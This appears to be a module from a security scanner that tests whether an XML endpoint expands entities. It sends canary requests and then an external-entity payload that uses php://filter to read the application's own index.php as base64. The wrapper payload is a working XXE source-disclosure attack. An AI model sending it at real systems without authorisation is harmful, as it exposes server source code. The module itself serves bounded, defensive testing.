"""Does an XML entity get expanded by the parser that reads the body?

Read-only and bounded. Three POSTs: a plain marker, the same marker as an
internal entity, and — only when the internal entity expands — one external
entity whose system identifier is `php://filter/convert.base64-encode` on the
application's own script.  That last step proves a source read without touching
`/etc/passwd`, `file://` or `http://`.  The plain request is the control: a
route that echoes the body cannot be told apart from a parser, so it stays
inconclusive.
"""
from __future__ import annotations

import base64
import binascii
import re
import uuid

from app.capabilities.base import Context, READ_ONLY, Result, fill, text

NAME = "xxe_entity_probe"
CATEGORY = "INPVAL"
MODE = "probe"
INTENT = READ_ONLY

_HINTS = (r"xml|soap|import|feed|upload|parse",)
_BLOB = re.compile(r"[A-Za-z0-9+/]{20,}={0,2}")


def _body(canary: str, entity: bool) -> bytes:
    if entity:
        return (
            '<?xml version="1.0" encoding="UTF-8"?>'
            f'<!DOCTYPE r [<!ENTITY c "{canary}">]>'
            "<r><v>&c;</v></r>").encode()
    return ('<?xml version="1.0" encoding="UTF-8"?>'
            f"<r><v>{canary}</v></r>").encode()


def _wrapper_body(script: str) -> bytes:
    """The PAT `XXE PHP Wrapper` shape, limited to the app's own script."""
    return (
        '<?xml version="1.0" encoding="UTF-8"?>'
        f'<!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/'
        f'resource={script}">]>'
        "<r><v>&x;</v></r>").encode()


def _php_blob(body: str) -> str:
    for match in _BLOB.finditer(body):
        blob = match.group(0)
        try:
            raw = base64.b64decode(blob + "=" * (-len(blob) % 4))
        except (ValueError, binascii.Error):
            continue
        if raw[:80].lstrip().startswith((b"<?php", b"<?=")):
            return blob[:24] + "…"
    return ""


def run(ctx: Context) -> list[Result]:
    route = ctx.route("xxe", _HINTS, methods=("POST",))
    if not route:
        return [Result(
            NAME, CATEGORY, "blocked",
            "No XML-accepting route in the inventory",
            "profile.routes.xxe is required; the probe never guesses a "
            "parser endpoint")]
    url = ctx.url(route)
    canary = "udjat" + uuid.uuid4().hex[:10]
    headers = {**ctx.headers, "Content-Type": "application/xml"}

    plain = ctx.send("POST", url, headers=headers, intent=INTENT,
                     body=_body(canary, False))
    entity = ctx.send("POST", url, headers=headers, intent=INTENT,
                      body=_body(canary, True))
    if int(plain.get("status") or 0) == 0 or int(entity.get("status") or 0) == 0:
        return [Result(
            NAME, CATEGORY, "blocked",
            "The XML route could not be reached",
            f"POST {route} -> {plain.get('status') or plain.get('error')} / "
            f"{entity.get('status') or entity.get('error')}", url=url)]

    plain_hit = canary in text(plain)
    entity_hit = canary in text(entity)
    evidence = (f"POST {route}: plain={plain.get('status')}"
                f"/{'echo' if plain_hit else 'no-marker'}, "
                f"entity={entity.get('status')}"
                f"/{'expanded' if entity_hit else 'no-marker'}")

    if not entity_hit:
        if int(entity.get("status") or 0) >= 400:
            return [Result(
                NAME, CATEGORY, "negative",
                "The XML route refused the DOCTYPE",
                evidence + "; a parser that rejects the declaration cannot "
                "expand the entity", url=url,
                status=int(entity.get("status") or 0))]
        return [Result(
            NAME, CATEGORY, "negative",
            "The internal entity was not expanded",
            evidence, url=url, status=int(entity.get("status") or 0))]

    if plain_hit:
        return [Result(
            NAME, CATEGORY, "inconclusive",
            "The plain marker comes back without any entity",
            evidence + "; the route echoes the request, so expansion cannot "
            "be told apart from reflection", url=url)]

    wrapper = ctx.send("POST", url, headers=headers, intent=INTENT,
                       body=_wrapper_body("index.php"))
    blob = _php_blob(text(wrapper))
    evidence += (f"; wrapper={wrapper.get('status')}"
                 f"/{'php-source' if blob else 'no-blob'}")
    if blob:
        return [Result(
            NAME, CATEGORY, "confirmed",
            "An external entity read the application's own source",
            evidence + f"; the php://filter entity returned a base64 blob that "
            f"decodes to a PHP source header ({blob}); no other path was read",
            url=url, status=int(wrapper.get("status") or 0),
            raw={"route": fill(route, "") or route, "signal": "php-wrapper"})]

    return [Result(
        NAME, CATEGORY, "candidate",
        "An internal XML entity was expanded",
        evidence + "; the marker appears only when it is declared as an "
        "entity, and the wrapper read returned no source blob", url=url,
        status=int(entity.get("status") or 0),
        raw={"route": fill(route, "") or route, "signal": "internal-entity"})]


__all__ = ["run", "NAME", "CATEGORY", "MODE"]
